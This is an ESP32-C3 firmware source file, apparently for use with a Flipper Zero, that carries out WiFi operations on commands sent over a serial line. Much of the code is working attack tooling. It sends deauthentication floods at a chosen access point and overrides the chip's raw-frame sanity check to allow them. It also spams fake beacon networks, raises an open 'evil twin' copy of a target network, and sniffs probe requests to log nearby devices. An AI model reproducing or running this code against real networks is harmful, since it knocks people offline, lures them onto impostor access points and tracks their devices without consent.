// ============================================================
//  C3 GHOST — ESP32-C3 UART Command Handler
//  
//  This firmware replaces the original TFT display code.
//  The ESP32-C3 now acts as a WiFi engine controlled by the
//  Flipper Zero over UART (115 200 baud, GPIO 13 TX / 14 RX).
//
//  UART protocol (newline-terminated plain text):
//
//    Flipper → ESP32
//      CMD:SCAN              — scan and return network list
//      CMD:ANALYZE           — start streaming channel-map
//      CMD:BEACON_START      — start beacon spam
//      CMD:BEACON_STOP       — stop beacon spam
//      CMD:DEAUTH:<BSSID>:<CH> — start deauth on target
//      CMD:PROBE_START       — start probe sniffer
//      CMD:PROBE_STOP        — stop probe sniffer
//      CMD:PKT_START         — start packet monitor
//      CMD:PKT_STOP          — stop packet monitor
//      CMD:EVILTWIN:<SSID>:<CH> — start evil-twin AP
//      CMD:SETCH:<n>         — set channel
//      CMD:STOP              — stop any active operation
//
//    ESP32 → Flipper
//      DATA:<ssid>,<bssid>,<rssi>,<ch>,<enc>  — scan result
//      OK                                      — scan done / ack
//      STAT:<total>,<mgmt>,<data>,<bcn>,<dth>  — pkt counters
//      PROBE:<mac_short>,<ssid>                — probe record
//      BURST:<n>                               — beacon bursts sent
//      FRAMES:<n>                              — deauth frames sent
//      CLIENTS:<n>                             — evil-twin clients
//      CHMAP:<c1>,<c2>,...,<c13>               — analyzer data
//      CH:<n>                                  — channel ack
// ============================================================

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_wifi_types.h>

// ──────────────────────────────────────────────────────────
//  UART (HardwareSerial on GPIO 13 TX, 14 RX)
// ──────────────────────────────────────────────────────────
#define UART_TX   13
#define UART_RX   14
#define UART_BAUD 115200
HardwareSerial FlipperSerial(1);

#define LED_PIN   18

// ──────────────────────────────────────────────────────────
//  Limits
// ──────────────────────────────────────────────────────────
#define MAX_NETWORKS 20
#define MAX_CLIENTS  20
#define MAX_PROBES   30

// ──────────────────────────────────────────────────────────
//  WiFi storage
// ──────────────────────────────────────────────────────────
struct WifiNetwork {
    char ssid[33];
    uint8_t bssid[6];
    int32_t rssi;
    uint8_t channel;
    bool    open;
};

struct WifiClient {
    uint8_t mac[6];
    uint8_t bssid[6];
    int8_t  rssi;
};

struct ProbeRequest {
    uint8_t mac[6];
    char    ssid[33];
    int8_t  rssi;
};

WifiNetwork networks[MAX_NETWORKS];
WifiClient  clients[MAX_CLIENTS];
ProbeRequest probes[MAX_PROBES];

uint8_t networkCount = 0;
uint8_t clientCount  = 0;
uint8_t probeCount   = 0;

// ──────────────────────────────────────────────────────────
//  Operation state
// ──────────────────────────────────────────────────────────
enum Op { OP_IDLE, OP_BEACON, OP_DEAUTH, OP_PROBE, OP_PKT, OP_EVILTWIN, OP_ANALYZE };
Op currentOp = OP_IDLE;

uint8_t  currentChannel = 1;
uint8_t  deauthTarget[6] = {0};
uint8_t  deauthChannel  = 1;
char     evilTwinSSID[33] = {0};
uint8_t  evilTwinChannel  = 1;

uint32_t packetCount = 0, mgmtCount = 0, dataCount = 0;
uint32_t beaconCount = 0, probeCount2 = 0, deauthCount = 0;
uint32_t burstCount  = 0, frameCount  = 0;

// ──────────────────────────────────────────────────────────
//  Beacon spam SSIDs
// ──────────────────────────────────────────────────────────
const char* SPAM_SSIDS[] = {
    "Free WiFi",
    "FBI Surveillance Van",
    "Not Your WiFi",
    "Virus.exe",
    "Pretty Fly for a WiFi",
    "Bill Wi the Science Fi",
    "SKYNET",
    "404 WiFi Not Found",
    "HackersNetwork",
    "YourMomsHouse"
};
const int SPAM_COUNT = 10;

// ──────────────────────────────────────────────────────────
//  Helpers
// ──────────────────────────────────────────────────────────
void macToStr(const uint8_t* mac, char* buf) {
    sprintf(buf, "%02X:%02X:%02X:%02X:%02X:%02X",
            mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

void parseMac(const char* str, uint8_t* mac) {
    unsigned int v[6];
    sscanf(str, "%02X:%02X:%02X:%02X:%02X:%02X",
           &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]);
    for(int i = 0; i < 6; i++) mac[i] = (uint8_t)v[i];
}

// ──────────────────────────────────────────────────────────
//  Raw frame transmit
// ──────────────────────────────────────────────────────────
int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) { return 0; }

void sendBeacon(const char* ssid, const uint8_t* bssid, uint8_t ch) {
    uint8_t pkt[128];
    memset(pkt, 0, sizeof(pkt));
    uint8_t hdr[] = {
        0x80,0x00, 0x00,0x00,
        0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
        0,0,0,0,0,0,
        0,0,0,0,0,0,
        0x00,0x00,
        0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
        0x64,0x00, 0x01,0x04,
    };
    memcpy(pkt, hdr, sizeof(hdr));
    memcpy(pkt+10, bssid, 6);
    memcpy(pkt+16, bssid, 6);
    int idx = sizeof(hdr);
    uint8_t sl = strlen(ssid);
    pkt[idx++]=0x00; pkt[idx++]=sl;
    memcpy(pkt+idx, ssid, sl); idx+=sl;
    pkt[idx++]=0x01; pkt[idx++]=0x08;
    pkt[idx++]=0x82; pkt[idx++]=0x84; pkt[idx++]=0x8B; pkt[idx++]=0x96;
    pkt[idx++]=0x24; pkt[idx++]=0x30; pkt[idx++]=0x48; pkt[idx++]=0x6C;
    pkt[idx++]=0x03; pkt[idx++]=0x01; pkt[idx++]=ch;
    esp_wifi_80211_tx(WIFI_IF_STA, pkt, idx, false);
}

void sendDeauth(const uint8_t* apMac, const uint8_t* clientMac) {
    uint8_t pkt[26]; memset(pkt,0,26);
    pkt[0]=0xC0;
    memcpy(pkt+4, clientMac, 6);
    memcpy(pkt+10, apMac, 6);
    memcpy(pkt+16, apMac, 6);
    pkt[24]=0x01;
    esp_wifi_80211_tx(WIFI_IF_STA, pkt, 26, false);
}

// ──────────────────────────────────────────────────────────
//  Promiscuous callback
// ──────────────────────────────────────────────────────────
void IRAM_ATTR snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
    wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
    uint8_t* d = p->payload;
    uint8_t  ft = d[0] & 0xFC;

    packetCount++;
    if(type == WIFI_PKT_MGMT) {
        mgmtCount++;
        if(ft==0x80) beaconCount++;
        if(ft==0xC0) deauthCount++;
        if(ft==0x40) {
            probeCount2++;
            if(probeCount < MAX_PROBES && p->rx_ctrl.sig_len > 25) {
                uint8_t sl = d[25]; if(sl>32) sl=32;
                bool found=false;
                for(int i=0;i<(int)probeCount;i++) {
                    if(memcmp(probes[i].mac, d+10, 6)==0){found=true;break;}
                }
                if(!found) {
                    memcpy(probes[probeCount].mac, d+10, 6);
                    memcpy(probes[probeCount].ssid, d+26, sl);
                    probes[probeCount].ssid[sl]='\0';
                    probes[probeCount].rssi = p->rx_ctrl.rssi;
                    probeCount++;
                }
            }
        }
    }
    if(type == WIFI_PKT_DATA) {
        dataCount++;
        if(clientCount < MAX_CLIENTS) {
            bool found=false;
            for(int i=0;i<(int)clientCount;i++){
                if(memcmp(clients[i].mac,d+10,6)==0){found=true;break;}
            }
            if(!found){
                memcpy(clients[clientCount].mac,d+10,6);
                memcpy(clients[clientCount].bssid,d+4,6);
                clients[clientCount].rssi=p->rx_ctrl.rssi;
                clientCount++;
            }
        }
    }
}

// ──────────────────────────────────────────────────────────
//  Command processor
// ──────────────────────────────────────────────────────────
void stopAll() {
    esp_wifi_set_promiscuous(false);
    WiFi.softAPdisconnect(true);
    WiFi.mode(WIFI_STA);
    currentOp   = OP_IDLE;
    packetCount = mgmtCount = dataCount = beaconCount = deauthCount = 0;
    burstCount  = frameCount = 0;
    probeCount  = clientCount = 0;
    memset(probes,0,sizeof(probes));
    memset(clients,0,sizeof(clients));
}

void processCommand(const char* cmd) {
    // SCAN
    if(strcmp(cmd, "SCAN") == 0) {
        stopAll();
        int n = WiFi.scanNetworks(false, true);
        if(n > MAX_NETWORKS) n = MAX_NETWORKS;
        networkCount = n;
        for(int i = 0; i < n; i++) {
            strncpy(networks[i].ssid, WiFi.SSID(i).c_str(), 32);
            networks[i].ssid[32]='\0';
            networks[i].rssi    = WiFi.RSSI(i);
            networks[i].channel = WiFi.channel(i);
            networks[i].open    = (WiFi.encryptionType(i) == WIFI_AUTH_OPEN);
            WiFi.BSSID(i, networks[i].bssid);

            char macBuf[18];
            macToStr(networks[i].bssid, macBuf);
            // DATA:ssid,bssid,rssi,ch,enc
            FlipperSerial.printf("DATA:%s,%s,%d,%d,%s\n",
                networks[i].ssid, macBuf,
                networks[i].rssi, networks[i].channel,
                networks[i].open ? "OPN" : "WPA");
        }
        WiFi.scanDelete();
        FlipperSerial.println("OK");
        return;
    }

    // ANALYZE
    if(strcmp(cmd, "ANALYZE") == 0) {
        stopAll();
        currentOp = OP_ANALYZE;
        return;
    }

    // BEACON_START
    if(strcmp(cmd, "BEACON_START") == 0) {
        stopAll();
        WiFi.mode(WIFI_STA);
        esp_wifi_set_channel(currentChannel, WIFI_SECOND_CHAN_NONE);
        currentOp = OP_BEACON;
        return;
    }
    if(strcmp(cmd, "BEACON_STOP") == 0) { stopAll(); return; }

    // DEAUTH:<BSSID>:<CH>
    if(strncmp(cmd, "DEAUTH:", 7) == 0) {
        stopAll();
        char mac[18]; uint8_t ch;
        sscanf(cmd+7, "%17[^:]:%hhu", mac, &ch);
        parseMac(mac, deauthTarget);
        deauthChannel = ch;
        WiFi.mode(WIFI_STA);
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        currentOp = OP_DEAUTH;
        return;
    }

    // PROBE_START / PROBE_STOP
    if(strcmp(cmd, "PROBE_START") == 0) {
        stopAll();
        WiFi.mode(WIFI_STA);
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_promiscuous_rx_cb(&snifferCb);
        currentOp = OP_PROBE;
        return;
    }
    if(strcmp(cmd, "PROBE_STOP") == 0) { stopAll(); return; }

    // PKT_START / PKT_STOP
    if(strcmp(cmd, "PKT_START") == 0) {
        stopAll();
        WiFi.mode(WIFI_STA);
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_promiscuous_rx_cb(&snifferCb);
        currentOp = OP_PKT;
        return;
    }
    if(strcmp(cmd, "PKT_STOP") == 0) { stopAll(); return; }

    // EVILTWIN:<SSID>:<CH>
    if(strncmp(cmd, "EVILTWIN:", 9) == 0) {
        stopAll();
        uint8_t ch;
        sscanf(cmd+9, "%32[^:]:%hhu", evilTwinSSID, &ch);
        evilTwinChannel = ch;
        WiFi.softAP(evilTwinSSID, NULL, ch, 0);
        currentOp = OP_EVILTWIN;
        return;
    }

    // SETCH:<n>
    if(strncmp(cmd, "SETCH:", 6) == 0) {
        currentChannel = atoi(cmd+6);
        if(currentChannel < 1)  currentChannel = 1;
        if(currentChannel > 13) currentChannel = 13;
        esp_wifi_set_channel(currentChannel, WIFI_SECOND_CHAN_NONE);
        FlipperSerial.printf("CH:%d\n", currentChannel);
        return;
    }

    // STOP
    if(strcmp(cmd, "STOP") == 0) { stopAll(); }
}

// ──────────────────────────────────────────────────────────
//  Setup
// ──────────────────────────────────────────────────────────
void setup() {
    Serial.begin(115200);
    FlipperSerial.begin(UART_BAUD, SERIAL_8N1, UART_RX, UART_TX);

    pinMode(LED_PIN, OUTPUT);

    WiFi.mode(WIFI_STA);
    WiFi.disconnect(true);
    WiFi.setSleep(false);
    esp_wifi_set_promiscuous(false);

    // Signal ready
    delay(500);
    FlipperSerial.println("READY");
}

// ──────────────────────────────────────────────────────────
//  Loop
// ──────────────────────────────────────────────────────────
static char cmdBuf[128];
static int  cmdLen = 0;

static uint32_t lastReport = 0;
static uint32_t lastHop    = 0;

void loop() {
    // ── Read incoming UART line ──────────────────────────
    while(FlipperSerial.available()) {
        char c = FlipperSerial.read();
        if(c == '\n') {
            cmdBuf[cmdLen] = '\0';
            // Strip "CMD:" prefix
            if(strncmp(cmdBuf, "CMD:", 4) == 0) {
                processCommand(cmdBuf + 4);
            }
            cmdLen = 0;
        } else if(cmdLen < (int)sizeof(cmdBuf) - 1) {
            cmdBuf[cmdLen++] = c;
        }
    }

    uint32_t now = millis();

    // ── Active operation ticks ──────────────────────────
    switch(currentOp) {

    case OP_BEACON: {
        uint8_t bssid[6];
        for(int i = 0; i < SPAM_COUNT; i++) {
            esp_fill_random(bssid, 6);
            bssid[0] = (bssid[0] & 0xFE) | 0x02;
            sendBeacon(SPAM_SSIDS[i], bssid, currentChannel);
            delay(2);
        }
        burstCount++;
        if(now - lastReport > 250) {
            FlipperSerial.printf("BURST:%lu\n", burstCount);
            lastReport = now;
        }
        break;
    }

    case OP_DEAUTH: {
        uint8_t broadcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        sendDeauth(deauthTarget, broadcast);
        sendDeauth(deauthTarget, broadcast);
        frameCount += 2;
        if(now - lastReport > 250) {
            FlipperSerial.printf("FRAMES:%lu\n", frameCount);
            lastReport = now;
        }
        delay(10);
        break;
    }

    case OP_PROBE: {
        // Channel hop every 500 ms
        if(now - lastHop > 500) {
            currentChannel = (currentChannel % 13) + 1;
            esp_wifi_set_channel(currentChannel, WIFI_SECOND_CHAN_NONE);
            FlipperSerial.printf("CH:%d\n", currentChannel);
            lastHop = now;
        }
        // Report new probes
        static uint8_t lastSentProbe = 0;
        while(lastSentProbe < probeCount) {
            ProbeRequest* p = &probes[lastSentProbe];
            FlipperSerial.printf("PROBE:%02X:%02X..%02X,%s\n",
                p->mac[0], p->mac[1], p->mac[5],
                p->ssid[0] ? p->ssid : "(any)");
            lastSentProbe++;
        }
        delay(50);
        break;
    }

    case OP_PKT: {
        // Channel hop every 200 ms
        if(now - lastHop > 200) {
            currentChannel = (currentChannel % 13) + 1;
            esp_wifi_set_channel(currentChannel, WIFI_SECOND_CHAN_NONE);
            FlipperSerial.printf("CH:%d\n", currentChannel);
            lastHop = now;
        }
        if(now - lastReport > 400) {
            FlipperSerial.printf("STAT:%lu,%lu,%lu,%lu,%lu\n",
                packetCount, mgmtCount, dataCount, beaconCount, deauthCount);
            lastReport = now;
        }
        delay(5);
        break;
    }

    case OP_EVILTWIN: {
        if(now - lastReport > 1000) {
            int n = WiFi.softAPgetStationNum();
            FlipperSerial.printf("CLIENTS:%d\n", n);
            lastReport = now;
        }
        delay(50);
        break;
    }

    case OP_ANALYZE: {
        int n = WiFi.scanNetworks(false, true);
        if(n > MAX_NETWORKS) n = MAX_NETWORKS;
        int chCount[15] = {0};
        for(int i = 0; i < n; i++) chCount[WiFi.channel(i)]++;
        WiFi.scanDelete();

        FlipperSerial.printf("CHMAP:%d,%d,%d,%d,%d,%d,%d,%d,%d,%d,%d,%d,%d\n",
            chCount[1],  chCount[2],  chCount[3],  chCount[4],
            chCount[5],  chCount[6],  chCount[7],  chCount[8],
            chCount[9],  chCount[10], chCount[11], chCount[12], chCount[13]);
        delay(800);
        break;
    }

    case OP_IDLE:
    default:
        break;
    }

    // LED heartbeat
    digitalWrite(LED_PIN, (millis() / 500) % 2);
}
